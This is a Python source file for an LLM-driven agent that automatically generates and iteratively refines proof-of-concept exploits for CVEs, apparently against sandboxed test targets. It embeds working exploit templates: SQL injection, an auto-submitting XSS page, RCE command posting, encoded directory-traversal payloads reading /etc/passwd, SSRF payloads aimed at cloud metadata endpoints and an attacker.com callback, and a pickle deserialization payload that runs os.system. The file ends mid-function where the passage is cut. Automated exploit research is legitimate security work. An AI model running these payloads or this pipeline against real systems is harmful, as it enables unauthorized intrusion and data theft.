"""
Generator Agent for creating exploit code.

Generates proof-of-concept exploits based on vulnerability analysis.

Primary path: multi-turn agentic generation (inner loop with tool use).
Fallback: one-shot specialized LLM generators and templates.

The outer refinement loop (orchestrator) feeds distilled learnings from
prior agentic sessions back into new sessions via FailureAnalyzer,
TechniqueTracker, and FeedbackPromptBuilder.
"""

from typing import Any, Optional, List

import structlog

from src.agents.base_agent import BaseAgent
from src.communication.agent_registry import AgentCapability
from src.communication.protocol import (
    ActionType,
    Message,
    ResponseMessage,
)
from src.config.settings import settings
from src.utils.exceptions import GenerationException

try:
    from src.utils.pipeline_trace import record as trace_record
except ImportError:
    trace_record = None

# Import specialized LLM-powered generators (fallback)
from src.agents.specialized_exploits.generators import (
    create_llm_sqli_exploit,
    create_llm_xss_exploit,
    create_llm_cmdi_exploit,
    create_llm_path_traversal_exploit,
    create_llm_ssrf_exploit,
    create_llm_deserialization_exploit,
    create_llm_auth_bypass_exploit,
)
from src.agents.specialized_exploits.base_exploit_agent import (
    ExploitGenerationContext,
    SourceCodeContext,
    AnalysisContext,
)

# Import feedback loop components
from src.agents.specialized_exploits.feedback_loop.failure_analyzer import (
    FailureAnalyzer,
)
from src.agents.specialized_exploits.feedback_loop.technique_tracker import (
    TechniqueTracker,
)
from src.agents.specialized_exploits.feedback_loop.models import (
    ExecutionFeedback,
    FailureAnalysis,
    FeedbackLoopConfig,
)

# Agentic generator (two-tier inner loop)
try:
    from src.agents.specialized_exploits.agentic_generator import (
        AgenticExploitGenerator,
        AgenticSessionSummary,
    )
    AGENTIC_AVAILABLE = True
except ImportError:
    AGENTIC_AVAILABLE = False
    AgenticExploitGenerator = None
    AgenticSessionSummary = None

logger = structlog.get_logger()


class ExploitTemplate:
    """Templates for common exploit types."""

    SQL_INJECTION = """#!/usr/bin/env python3
\"\"\"
SQL Injection Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys

# Configuration
TARGET_URL = "{target_url}"
VULNERABLE_PARAM = "{param}"

def exploit():
    \"\"\"Execute SQL injection attack.\"\"\"
    # SQL injection payload
    payload = "{payload}"

    params = {{
        VULNERABLE_PARAM: payload
    }}

    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Payload: {{payload}}")

    try:
        response = requests.get(TARGET_URL, params=params, timeout=10)

        if response.status_code == 200:
            print("[+] Request successful")
            print(f"[+] Response length: {{len(response.text)}}")

            # Check for success indicators
            if {success_check}:
                print("[+] EXPLOITATION SUCCESSFUL!")
                return True
            else:
                print("[-] Exploitation may have failed")
                return False
        else:
            print(f"[-] Request failed with status: {{response.status_code}}")
            return False

    except Exception as e:
        print(f"[-] Error: {{e}}")
        return False

if __name__ == "__main__":
    success = exploit()
    sys.exit(0 if success else 1)
"""

    XSS = """<!DOCTYPE html>
<html>
<head>
    <title>XSS Exploit - {cve_id}</title>
</head>
<body>
    <h1>XSS Proof of Concept</h1>
    <p>Target: {target_url}</p>

    <script>
    // XSS Payload
    function exploit() {{
        var payload = '{payload}';
        var targetUrl = '{target_url}';

        // Inject payload
        var form = document.createElement('form');
        form.method = 'POST';
        form.action = targetUrl;

        var input = document.createElement('input');
        input.name = '{param}';
        input.value = payload;
        form.appendChild(input);

        document.body.appendChild(form);
        form.submit();
    }}

    // Auto-execute
    window.onload = function() {{
        console.log('[*] Executing XSS exploit...');
        exploit();
    }};
    </script>
</body>
</html>
"""

    RCE = """#!/usr/bin/env python3
\"\"\"
Remote Code Execution Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys

TARGET_URL = "{target_url}"
COMMAND = "{command}"

def exploit():
    \"\"\"Execute remote code execution attack.\"\"\"
    # RCE payload
    payload = {{
        "{param}": COMMAND
    }}

    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Command: {{COMMAND}}")

    try:
        response = requests.post(TARGET_URL, data=payload, timeout=10)

        print(f"[*] Status Code: {{response.status_code}}")
        print(f"[*] Response:\\n{{response.text[:500]}}")

        # Check if command executed
        if "root" in response.text or "uid=" in response.text:
            print("[+] REMOTE CODE EXECUTION SUCCESSFUL!")
            return True
        else:
            print("[!] Execution status unclear")
            return False

    except Exception as e:
        print(f"[-] Error: {{e}}")
        return False

if __name__ == "__main__":
    exploit()
"""

    DIRECTORY_TRAVERSAL = """#!/usr/bin/env python3
\"\"\"
Directory Traversal Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys

TARGET_URL = "{target_url}"
TARGET_FILE = "{target_file}"

def exploit():
    \"\"\"Execute directory traversal attack.\"\"\"
    # Directory traversal payloads
    payloads = [
        f"../../../{{TARGET_FILE}}",
        f"....//....//....//{{TARGET_FILE}}",
        f"..%2f..%2f..%2f{{TARGET_FILE}}",
        f"..%252f..%252f..%252f{{TARGET_FILE}}",
    ]

    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Attempting to read: {{TARGET_FILE}}")

    for i, payload in enumerate(payloads, 1):
        print(f"\\n[*] Payload {{i}}/{{len(payloads)}}: {{payload}}")

        try:
            # Test with GET parameter
            response = requests.get(
                TARGET_URL,
                params={{"{param}": payload}},
                timeout=10
            )

            print(f"[*] Status Code: {{response.status_code}}")

            # Check for successful file read
            if response.status_code == 200 and len(response.text) > 0:
                # Look for file content indicators
                if any(indicator in response.text.lower() for indicator in ["root:", "etc/", "usr/", "[extensions]"]):
                    print("[+] DIRECTORY TRAVERSAL SUCCESSFUL!")
                    print(f"[+] File content (first 200 chars):\\n{{response.text[:200]}}")
                    return True

        except Exception as e:
            print(f"[-] Payload {{i}} failed: {{e}}")

    print("[-] All payloads failed")
    return False

if __name__ == "__main__":
    success = exploit()
    sys.exit(0 if success else 1)
"""

    SSRF = """#!/usr/bin/env python3
\"\"\"
Server-Side Request Forgery (SSRF) Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys
import time

TARGET_URL = "{target_url}"
CALLBACK_URL = "{callback_url}"

def exploit():
    \"\"\"Execute SSRF attack.\"\"\"
    # SSRF payloads targeting internal services
    payloads = [
        "http://localhost/admin",
        "http://127.0.0.1:8080/",
        "http://169.254.169.254/latest/meta-data/",  # AWS metadata
        "http://metadata.google.internal/",  # GCP metadata
        "file:///etc/passwd",
        CALLBACK_URL if CALLBACK_URL else "http://attacker.com/callback",
    ]

    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Testing SSRF payloads...")

    for i, payload in enumerate(payloads, 1):
        print(f"\\n[*] Payload {{i}}/{{len(payloads)}}: {{payload}}")

        try:
            response = requests.post(
                TARGET_URL,
                data={{"{param}": payload}},
                json={{"{param}": payload}},
                timeout=10
            )

            print(f"[*] Status Code: {{response.status_code}}")
            print(f"[*] Response length: {{len(response.text)}}")

            # Check for SSRF success indicators
            if response.status_code == 200:
                content = response.text.lower()

                # Check for internal service responses
                if any(indicator in content for indicator in [
                    "root:",
                    "ami-id",
                    "instance-id",
                    "metadata",
                    "internal",
                    "localhost",
                ]):
                    print("[+] SSRF SUCCESSFUL!")
                    print(f"[+] Response (first 300 chars):\\n{{response.text[:300]}}")
                    return True

        except requests.exceptions.Timeout:
            print("[!] Request timed out - possible SSRF to slow service")
        except Exception as e:
            print(f"[-] Payload {{i}} error: {{e}}")

    print("[-] No clear SSRF success detected")
    return False

if __name__ == "__main__":
    success = exploit()
    sys.exit(0 if success else 1)
"""

    DESERIALIZATION = """#!/usr/bin/env python3
\"\"\"
Deserialization Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys
import base64
import pickle

TARGET_URL = "{target_url}"

def exploit():
    \"\"\"Execute deserialization attack.\"\"\"
    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Creating malicious serialized payload...")

    # Create a simple payload that executes a command
    class ExploitPayload:
        def __reduce__(self):
            import os
            # Safe command for testing
            return (os.system, ('echo "DESERIALIZATION SUCCESSFUL"',))

    try:
        # Serialize the payload
        serialized = pickle.dumps(ExploitPayload())
        payload_b64 = base64.b64encode(serialized).decode()

        print(f"[*] Payload size: {{len(payload_b64)}} bytes")

        # Send payload
        response = requests.post(
            TARGET_URL,
            data={{"{param}": payload_b64}},
            cookies={{"{param}": payload_b64}},
            headers={{"X-Serialized-Data": payload_b64}},
            timeout=10
        )

        print(f"[*] Status Code: {{response.status_code}}")
        print(f"[*] Response:\\n{{response.text[:500]}}")

        # Check for successful deserialization
        if "DESERIALIZATION SUCCESSFUL" in response.text:
            print("[+] DESERIALIZATION ATTACK SUCCESSFUL!")
            return True
        elif response.status_code == 500:
            print("[!] Server error - payload may have executed")
            return True
        else:
            print("[-] Attack status unclear")
            return False

    except Exception as e:
        print(f"[-] Error: {{e}}")
        return False

if __name__ == "__main__":
    success = exploit()
    sys.exit(0 if success else 1)
"""


class GeneratorAgent(BaseAgent):
    """
    Generator agent for exploit code creation.

    Generates exploits using:
    - Templates for common vulnerability types
    - LLM for complex or novel vulnerabilities
    - Refinement based on validation feedback
    """

    def __init__(
        self,
        agent_id: str = "generator-1",
        redis_client: Optional[Any] = None,
        agent_registry: Optional[Any] = None,
    ):
        """
        Initialize generator agent.

        Args:
            agent_id: Unique agent identifier
            redis_client: Redis client instance
            agent_registry: Agent registry instance
        """
        super().__init__(
            agent_id=agent_id,
            agent_type="generator",
            redis_client=redis_client,
            agent_registry=agent_registry,
        )

        self.settings = settings
        self.llm_client = None  # Initialized on start

        # Docker client for agentic generation workspace containers
        self.docker_client = None

        # Feedback loop components (initialized on start)
        self.failure_analyzer = None

        # Workflow-scoped technique trackers to maintain state across refinements
        self.workflow_technique_trackers = {}  # workflow_id -> TechniqueTracker

        # Workflow-scoped session summaries (inner -> outer bridge)
        self.workflow_session_summaries = {}  # workflow_id -> list[AgenticSessionSummary]

        self.logger = logger.bind(
            component="generator_agent",
            agent_id=self.agent_id,
        )

    def get_capabilities(self) -> list[AgentCapability]:
        """Return generator capabilities."""
        return [
            AgentCapability(
                action=ActionType.GENERATE_EXPLOIT.value,
                description="Generate exploit code based on analysis",
                parameters={
                    "cve_id": "string (required)",
                    "analysis": "dict (required)",
                    "target_url": "string (optional)",
                    "workflow_id": "string (optional)",
                },
                timeout=600,
            ),
            AgentCapability(
                action=ActionType.REFINE_EXPLOIT.value,
                description="Refine exploit based on validation feedback",
                parameters={
                    "cve_id": "string (required)",
                    "exploit_code": "string (required)",
                    "feedback": "dict (required)",
                },
                timeout=600,
            ),
        ]

    async def start(self) -> None:
        """Start the agent and initialize LLM client + Docker."""
        # LLM client (LangChain, for fallback one-shot generation)
        try:
            if self.settings.llm.primary_provider == "openai":
                from langchain_openai import ChatOpenAI
                self.llm_client = ChatOpenAI(
                    model=self.settings.llm.openai_model,
                    temperature=0.7,
                    max_tokens=4096,
                    api_key=self.settings.llm.openai_api_key,
                )
            elif self.settings.llm.primary_provider == "anthropic":
                from langchain_anthropic import ChatAnthropic
                self.llm_client = ChatAnthropic(
                    model=self.settings.llm.anthropic_model,
                    temperature=0.7,
                    max_tokens=4096,
                    api_key=self.settings.llm.anthropic_api_key,
                )

            self.logger.info("llm_client_initialized")

        except Exception as e:
            self.logger.error("llm_initialization_failed", error=str(e))
            self.llm_client = None

        # Docker client for agentic generation workspace containers
        try:
            import docker
            self.docker_client = docker.from_env()
            self.docker_client.ping()
            self.logger.info("docker_client_initialized_for_agentic_generation")
        except Exception as e:
            self.logger.warning("docker_not_available_for_agentic", error=str(e))
            self.docker_client = None

        # Feedback loop components
        try:
            self.failure_analyzer = FailureAnalyzer()
            self.logger.info("feedback_loop_components_initialized")
        except Exception as e:
            self.logger.error("feedback_loop_init_failed", error=str(e))

        await super().start()

    async def handle_message(self, message: Message) -> Optional[ResponseMessage]:
        """Handle incoming generation requests."""
        try:
            if message.action == ActionType.GENERATE_EXPLOIT:
                return await self._handle_generate_exploit(message)
            elif message.action == ActionType.REFINE_EXPLOIT:
                return await self._handle_refine_exploit(message)
            else:
                self.logger.warning("unknown_action", action=message.action)
                return message.create_response(
                    self.agent_id,
                    {},
                    error={"message": f"Unknown action: {message.action}"},
                )

        except Exception as e:
            self.logger.error(
                "message_handling_error",
                error=str(e),
                message_id=message.message_id,
            )
            return message.create_response(
                self.agent_id,
                {},
                error={"message": str(e), "type": type(e).__name__},
            )

    def _convert_analysis_to_context(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> ExploitGenerationContext:
        """Convert analysis dict to ExploitGenerationContext for specialized generators."""

        # Build AnalysisContext from analyzer results
        analysis_context = AnalysisContext(
            vulnerability_type=analysis.get("vulnerability_type"),
            severity_assessment=analysis.get("severity_assessment"),
            attack_vectors=analysis.get("attack_vectors", []),
            exploitable_functions=analysis.get("exploitable_functions", []),
            input_validation_gaps=analysis.get("input_validation_gaps", []),
            exploit_strategy=analysis.get("exploit_strategy"),
            code_analysis=analysis.get("code_analysis"),
            confidence_score=analysis.get("confidence_score"),
            recommendations=analysis.get("recommendations", []),
            exploit_primitives=analysis.get("exploit_primitives"),
            patch_completeness=analysis.get("patch_completeness"),
            detected_cwe=analysis.get("detected_cwe"),
        )

        # Build SourceCodeContext if available
        # Fields come from AnalysisResult (source_code_snippet, vulnerable_file_path,
        # language, framework, vulnerable_function) or legacy names as fallback.
        source_code_context = None
        snippet = (
            analysis.get("source_code_snippet")
            or analysis.get("code_snippet")
            or analysis.get("source_code")
        )
        if snippet:
            source_code_context = SourceCodeContext(
                repository_url=analysis.get("repository_url"),
                file_path=analysis.get("vulnerable_file_path") or analysis.get("file_path"),
                code_snippet=snippet,
                language=analysis.get("language"),
                framework=analysis.get("framework"),
                vulnerable_function=analysis.get("vulnerable_function"),
                vulnerable_line=analysis.get("vulnerable_line"),
            )

        # Build full exploit generation context
        return ExploitGenerationContext(
            cve_id=cve_id,
            description=analysis.get("vulnerability_description", ""),
            target_url=target_url,
            vulnerability_type=analysis.get("vulnerability_type", "unknown"),
            subcategory=analysis.get("subcategory"),
            technology=analysis.get("technology"),
            source_code=source_code_context,
            analysis=analysis_context,
            additional_config=analysis.get("additional_config"),
        )

    async def _handle_generate_exploit(self, message: Message) -> ResponseMessage:
        """Handle exploit generation request.

        Primary path: agentic generation (multi-turn LLM with tools).
        Fallback: one-shot specialized LLM generators, then templates.
        """
        cve_id = message.payload.get("cve_id")
        analysis = message.payload.get("analysis")
        target_url = message.payload.get("target_url", "http://localhost:8080")
        workflow_id = message.payload.get("workflow_id")
        gui_run_id = message.payload.get("gui_run_id")
        env_handle = message.payload.get("environment_handle") or {}
        workflow_network = env_handle.get("workflow_network_name")

        if not cve_id or not analysis:
            raise GenerationException("cve_id and analysis are required")

        self.logger.info(
            "generating_exploit",
            cve_id=cve_id,
            workflow_id=workflow_id,
        )

        try:
            vuln_type = analysis.get("vulnerability_type", "").lower()
            description = analysis.get("vulnerability_description", "")
            exploit = None
            session_summary_dict = None
            target_unreachable = False

            # ----- PRIMARY PATH: Agentic generation -----
            if (AGENTIC_AVAILABLE
                    and self.docker_client is not None
                    and self.settings.agent.enable_agentic_generation):
                self.logger.info(
                    "attempting_agentic_generation",
                    cve_id=cve_id, vuln_type=vuln_type,
                )
                try:
                    from src.agents.specialized_exploits.budget_scaler import steps_for_complexity
                    adjusted_steps = steps_for_complexity(
                        base_steps=self.settings.agent.agentic_max_steps,
                        vulnerability_type=vuln_type,
                        cvss_score=float(analysis.get("cvss_score", 0)) if analysis else 0.0,
                        attack_complexity=str(analysis.get("attack_complexity", "")) if analysis else "",
                        is_multi_step=bool(analysis.get("is_multi_step")) if analysis else False,
                        num_stages=len(analysis.get("exploit_stages") or []) if analysis else 0,
                    )
                    agentic = AgenticExploitGenerator(
                        docker_client=self.docker_client,
                        max_steps=adjusted_steps,
                        total_timeout=self.settings.agent.agentic_total_timeout,
                        network_name=workflow_network,
                    )
                    result = await agentic.generate(
                        cve_id=cve_id,
                        description=description,
                        vulnerability_type=vuln_type,
                        target_url=target_url,
                        analysis=analysis,
                        workflow_id=workflow_id,
                        gui_run_id=gui_run_id,
                    )

                    if result.get("exploit") and result["exploit"].get("code"):
                        exploit = result["exploit"]
                        self.logger.info(
                            "agentic_generation_succeeded",
                            cve_id=cve_id,
                            submitted=result.get("success", False),
                        )

                    summary = result.get("session_summary")
                    if summary:
                        if workflow_id:
                            self.workflow_session_summaries.setdefault(workflow_id, []).append(summary)
                        session_summary_dict = summary.to_dict() if hasattr(summary, "to_dict") else None

                    # Track whether target was unreachable (infra issue)
                    if result.get("target_unreachable"):
                        target_unreachable = True

                except Exception as e:
                    self.logger.warning(
                        "agentic_generation_failed_falling_back",
                        error=str(e), cve_id=cve_id,
                    )

            # ----- FALLBACK: Specialized one-shot LLM generators -----
            if exploit is None:
                self.logger.info("falling_back_to_specialized_generators", vuln_type=vuln_type)
                exploit = await self._fallback_generate(cve_id, analysis, target_url, vuln_type)

            self.logger.info(
                "exploit_generated",
                cve_id=cve_id,
                exploit_length=len(exploit["code"]),
                method=exploit.get("generation_method", "fallback"),
            )

            response_payload = {
                "cve_id": cve_id,
                "workflow_id": workflow_id,
                "exploit": exploit,
            }
            if session_summary_dict:
                response_payload["session_summary"] = session_summary_dict
            if target_unreachable:
                response_payload["target_unreachable"] = True

            return message.create_response(self.agent_id, response_payload)

        except Exception as e:
            self.logger.error("generation_failed", error=str(e), cve_id=cve_id)
            return message.create_response(
                self.agent_id,
                {"cve_id": cve_id},
                error={"message": str(e), "type": type(e).__name__},
            )

    async def _fallback_generate(
        self, cve_id: str, analysis: dict, target_url: str, vuln_type: str,
    ) -> dict:
        """One-shot specialized generators and template fallback."""
        context = self._convert_analysis_to_context(cve_id, analysis, target_url)
        exploit = None
        try:
            description = context.description or analysis.get("vulnerability_description", "")
            parameter = analysis.get("vulnerable_parameter", "id")
            source_code_context = context.source_code

            analysis_context = context.analysis
            if "sqli" in vuln_type or "sql injection" in vuln_type:
                exploit = create_llm_sqli_exploit(
                    cve_id=cve_id, target_url=target_url, description=description,
                    parameter=parameter, database=analysis.get("database_type", "mysql"),
                    use_llm=True, source_code=source_code_context,
                    analysis=analysis_context,
                )
            elif "xss" in vuln_type or "cross-site scripting" in vuln_type:
                exploit = create_llm_xss_exploit(
                    cve_id=cve_id, target_url=target_url, description=description,
                    parameter=parameter, xss_type=analysis.get("xss_type", "reflected"),
                    use_llm=True, source_code=source_code_context,
                    analysis=analysis_context,
                )
            elif "rce" in vuln_type or "remote code execution" in vuln_type or "command injection" in vuln_type:
                exploit = create_llm_cmdi_exploit(
                    cve_id=cve_id, target_url=target_url, description=description,
                    parameter=parameter, os_type=analysis.get("os_type", "linux"),
                    use_llm=True, source_code=source_code_context,
                    analysis=analysis_context,
                )
            elif "directory traversal" in vuln_type or "path traversal" in vuln_type:
                exploit = create_llm_path_traversal_exploit(
                    cve_id=cve_id, target_url=target_url, description=description,
                    parameter=parameter, os_type=analysis.get("os_type", "linux"),
                    use_llm=True, source_code=source_code_context,
                    analysis=analysis_context,
                )
            elif "ssrf" in vuln_type or "server-side request forgery" in vuln_type:
                exploit = create_llm_ssrf_exploit(
                    cve_id=cve_id, target_url=target_url, description=description,
                    parameter=parameter, ssrf_type=analysis.get("ssrf_type", "basic"),
                    use_llm=True, source_code=source_code_context,
                    analysis=analysis_context,
                )
            elif "deserialization" in vuln_type:
                exploit = create_llm_deserialization_exploit(
                    cve_id=cve_id, target_url=target_url, description=description,
                    parameter=parameter, language=analysis.get("language", "python"),
                    command=analysis.get("command", "id"),
                    use_llm=True, source_code=source_code_context,
                    analysis=analysis_context,
                )
            elif "auth" in vuln_type or "bypass" in vuln_type or "authorization" in vuln_type:
                exploit = create_llm_auth_bypass_exploit(
                    cve_id=cve_id, target_url=target_url, description=description,
                    bypass_type=analysis.get("bypass_type", "sqli"),
                    target_user=analysis.get("target_user", "admin"),
                    use_llm=True, source_code=source_code_context,
                    analysis=analysis_context,
                )
            else:
                self.logger.warning("unknown_vuln_type_using_generic_llm", vuln_type=vuln_type)
                exploit = await self._generate_with_llm(cve_id, analysis, target_url)

            if exploit and not isinstance(exploit, dict):
                exploit = None
            if exploit and exploit.get("success") is False:
                self.logger.warning("specialized_generator_failed", vuln_type=vuln_type)
                exploit = None

        except Exception as e:
            self.logger.error("specialized_generator_exception", vuln_type=vuln_type, error=str(e))
            exploit = None

        if exploit is None:
            self.logger.info("falling_back_to_template_based_generation", vuln_type=vuln_type)
            if "sqli" in vuln_type or "sql injection" in vuln_type:
                exploit = self._generate_sqli_exploit(cve_id, analysis, target_url)
            elif "xss" in vuln_type or "cross-site scripting" in vuln_type:
                exploit = self._generate_xss_exploit(cve_id, analysis, target_url)
            elif "rce" in vuln_type or "remote code execution" in vuln_type:
                exploit = self._generate_rce_exploit(cve_id, analysis, target_url)
            elif "directory traversal" in vuln_type or "path traversal" in vuln_type:
                exploit = self._generate_directory_traversal_exploit(cve_id, analysis, target_url)
            elif "ssrf" in vuln_type or "server-side request forgery" in vuln_type:
                exploit = self._generate_ssrf_exploit(cve_id, analysis, target_url)
            elif "deserialization" in vuln_type or "unsafe deserialization" in vuln_type:
                exploit = self._generate_deserialization_exploit(cve_id, analysis, target_url)
            else:
                exploit = await self._generate_with_llm(cve_id, analysis, target_url)

        return exploit

    async def _handle_refine_exploit(self, message: Message) -> ResponseMessage:
        """Handle exploit refinement -- two-tier architecture.

        Primary: start a fresh agentic session seeded with distilled
        learnings from prior sessions (via FailureAnalyzer, TechniqueTracker,
        FeedbackPromptBuilder).
        Fallback: one-shot LLM refinement.
        """
        cve_id = message.payload.get("cve_id")
        workflow_id = message.payload.get("workflow_id")
        gui_run_id = message.payload.get("gui_run_id")
        previous_exploit = message.payload.get("previous_exploit")
        validation_feedback = message.payload.get("validation_feedback", {})
        iteration = message.payload.get("iteration", 1)
        attempt_history = message.payload.get("attempt_history", [])
        analysis = message.payload.get("analysis", {})
        target_url = message.payload.get("target_url", "")
        prev_session_summary_raw = message.payload.get("session_summary")
        env_handle = message.payload.get("environment_handle") or {}
        workflow_network = env_handle.get("workflow_network_name")

        if not previous_exploit:
            raise GenerationException("previous_exploit is required for refinement")

        exploit_code = previous_exploit.get("code", "")
        vulnerability_type = previous_exploit.get("type", "unknown")

        self.logger.info(
            "refining_exploit_two_tier",
            cve_id=cve_id,
            vuln_type=vulnerability_type,
            iteration=iteration,
            workflow_id=workflow_id,
        )

        try:
            # ── Distillation: use existing feedback loop components ──

            import hashlib
            from datetime import datetime
            from src.agents.specialized_exploits.feedback_loop.prompt_builder import FeedbackPromptBuilder
            from src.agents.specialized_exploits.feedback_loop.models import AttemptSummary, ErrorType

            # TechniqueTracker -- persist across all sessions in this workflow.
            # NOTE: add_attempt() is deferred until after failure_analysis is known
            # so we can skip it for PARTIAL_SUCCESS (avoid blacklisting the correct technique).
            if workflow_id not in self.workflow_technique_trackers:
                self.workflow_technique_trackers[workflow_id] = TechniqueTracker()
            technique_tracker = self.workflow_technique_trackers[workflow_id]

            config = FeedbackLoopConfig()
            prompt_builder = FeedbackPromptBuilder(config, technique_tracker)

            # Resolve the richest agentic session summary across all sessions in this
            # workflow — pick by tool_call_count so we use the most explored session,
            # not just the most recent (which may be a thin "pre-flight failed" session).
            all_summaries = self.workflow_session_summaries.get(workflow_id, [])

            # Also try to fold in the summary shipped in this refinement payload
            if prev_session_summary_raw and AGENTIC_AVAILABLE:
                try:
                    payload_summary = AgenticSessionSummary.from_dict(prev_session_summary_raw)
                    # Only add if not already recorded (avoid duplicates)
                    if not any(
                        s.tool_call_count == payload_summary.tool_call_count
                        and s.failure_reason == payload_summary.failure_reason
                        for s in all_summaries
                    ):
                        self.workflow_session_summaries.setdefault(workflow_id, []).append(payload_summary)
                        all_summaries = self.workflow_session_summaries[workflow_id]
                except Exception:
                    pass

            prev_summary = (
                max(all_summaries, key=lambda s: s.tool_call_count)
                if all_summaries else None
            )

            # ── FailureAnalyzer: choose the right analysis path ──
            # If we have an agentic session summary AND it didn't reach the
            # validator (no validation feedback), use analyze_session().
            # If we have real validation output (stderr/stdout), use analyze().
            failure_analysis = None
            has_real_validation = bool(
                validation_feedback.get("logs") or
                validation_feedback.get("evidence", {}).get("stderr")
            )

            if self.failure_analyzer:
                if prev_summary is not None and not has_real_validation:
                    # Outer loop: agentic session ended without reaching validator
                    failure_analysis = self.failure_analyzer.analyze_session(prev_summary)
                    self.logger.info(
                        "failure_analyzed_from_session",
                        error_type=failure_analysis.error_type.value,
                        source="agentic_session_summary",
                    )
                else:
                    # Classic path: validator ran and returned output
                    exec_feedback = ExecutionFeedback(
                        exit_code=validation_feedback.get("evidence", {}).get("exit_code", -1),
                        stdout=validation_feedback.get("logs", ""),
                        stderr=validation_feedback.get("evidence", {}).get("stderr", ""),
                        execution_time=validation_feedback.get("execution_time", 0),
                        success=validation_feedback.get("success", False),
                        success_indicators_found=validation_feedback.get(
                            "success_indicators", {}).get("keywords_found", []),
                        expected_indicators=["SUCCESS", "SUCCESSFUL", "EXPLOITED", "root:x:0:0"],
                        attempt_number=iteration,
                    )
                    failure_analysis = self.failure_analyzer.analyze(exec_feedback)
                    self.logger.info(
                        "failure_analyzed_from_execution",
                        error_type=failure_analysis.error_type.value,
                        confidence=failure_analysis.confidence,
                    )

            # ── Technique tracking ──
            # Only record as "tried" when it actually FAILED (not partial success).
            # This prevents blacklisting the correct technique when it partially worked.
            if failure_analysis and failure_analysis.error_type != ErrorType.PARTIAL_SUCCESS:
                technique_tracker.add_attempt(
                    exploit_code=exploit_code,
                    vulnerability_type=vulnerability_type,
                    attempt_number=iteration,
                )
            else:
                self.logger.info(
                    "skipping_technique_tracking_partial_success",
                    cve_id=cve_id,
                    iteration=iteration,
                )

            # ── LLM Strategic Failure Analysis ──
            # For LOGIC_ERROR, PARTIAL_SUCCESS, or UNKNOWN — use LLM to analyze
            # exact tool call history and identify the missing exploit element.
            if (
                failure_analysis
                and failure_analysis.error_type in (
                    ErrorType.LOGIC_ERROR, ErrorType.PARTIAL_SUCCESS, ErrorType.UNKNOWN,
                )
                and prev_summary is not None
                and getattr(prev_summary, "tool_call_history", None)
            ):
                try:
                    from src.agents.specialized_exploits.feedback_loop.llm_failure_analyzer import LLMFailureAnalyzer
                    llm_analyzer = LLMFailureAnalyzer()
                    cve_desc = (analysis or {}).get("description", "")
                    llm_result = llm_analyzer.analyze_with_history(
                        tool_history=prev_summary.tool_call_history,
                        cve_id=cve_id,
                        vulnerability_type=vulnerability_type,
                        cve_description=cve_desc,
                        existing_analysis=failure_analysis,
                    )
                    if llm_result:
                        failure_analysis = llm_analyzer.merge_into_failure_analysis(
                            llm_result, failure_analysis,
                        )
                        self.logger.info(
                            "llm_strategic_analysis_merged",
                            missing_element=failure_analysis.missing_element[:100],
                            num_payloads=len(failure_analysis.llm_specific_payloads),
                        )
                except Exception as exc:
                    self.logger.debug("llm_strategic_analysis_skipped", error=str(exc))

            # ── Short-circuit for INFRASTRUCTURE_ERROR ──
            # If the failure is infrastructure (DNS/network), don't burn
            # another agentic session.  Return the best code we have.
            if failure_analysis and failure_analysis.error_type == ErrorType.INFRASTRUCTURE_ERROR:
                self.logger.info(
                    "infrastructure_error_skipping_agentic_refinement",
                    cve_id=cve_id,
                    iteration=iteration,
                )
                response_payload = {
                    "cve_id": cve_id,
                    "workflow_id": workflow_id,
                    "exploit": previous_exploit,
                    "iteration": iteration,
                    "target_unreachable": True,
                }
                return message.create_response(self.agent_id, response_payload)

            # ── FeedbackPromptBuilder: build_agentic_seed() for the new session ──
            # This is the key outer-loop distillation step -- it produces a
            # structured briefing document, NOT a code-fix prompt.
            if trace_record and workflow_id and analysis:
                trace_record(
                    workflow_id,
                    "refinement_analysis_context",
                    iteration=iteration,
                    vulnerable_parameter=analysis.get("vulnerable_parameter", ""),
                    entry_points=analysis.get("entry_points", [])[:5],
                    error_type=failure_analysis.error_type.value if failure_analysis else "",
                )
            prior_learnings = None
            dimensional_score = None
            if prev_summary is not None and failure_analysis is not None:
                # Compute dimensional score if tool history is available
                if getattr(prev_summary, "tool_call_history", None):
                    try:
                        from src.agents.specialized_exploits.feedback_loop.llm_failure_analyzer import LLMFailureAnalyzer
                        dim_scorer = LLMFailureAnalyzer()
                        cve_desc = (analysis or {}).get("description", "")
                        dimensional_score = dim_scorer.score_dimensions(
                            tool_history=prev_summary.tool_call_history,
                            cve_id=cve_id,
                            vulnerability_type=vulnerability_type,
                            cve_description=cve_desc,
                            validation_output=validation_feedback.get("logs", ""),
                        )
                    except Exception:
                        pass

                prior_learnings = prompt_builder.build_agentic_seed(
                    summary=prev_summary,
                    analysis=failure_analysis,
                    cve_id=cve_id,
                    vulnerability_type=vulnerability_type,
                    outer_iteration=iteration,
                    dimensional_score=dimensional_score,
                    analysis_context=analysis,
                )
                # Prepend merged context from ALL prior sessions so reconnaissance,
                # observations, and approaches from earlier (potentially richer)
                # sessions are not lost when only the richest summary feeds the seed.
                if len(all_summaries) > 1:
                    merged_ctx = prompt_builder.build_agentic_seed_merged(
                        summaries=all_summaries,
                        cve_id=cve_id,
                        vulnerability_type=vulnerability_type,
                    )
                    if merged_ctx:
                        prior_learnings = merged_ctx + "\n\n" + prior_learnings
                self.logger.info("agentic_seed_built", length=len(prior_learnings))
            elif failure_analysis is not None:
                # No session summary yet (first refinement after template/one-shot)
                # Fall back to building a classic refinement prompt as seed
                exec_fb = ExecutionFeedback(
                    exit_code=validation_feedback.get("evidence", {}).get("exit_code", -1),
                    stdout=validation_feedback.get("logs", ""),
                    stderr=validation_feedback.get("evidence", {}).get("stderr", ""),
                    execution_time=validation_feedback.get("execution_time", 0),
                    success=False,
                    attempt_number=iteration,
                )
                prior_learnings = prompt_builder.build_refinement_prompt(
                    original_code=exploit_code,
                    feedback=exec_fb,
                    analysis=failure_analysis,
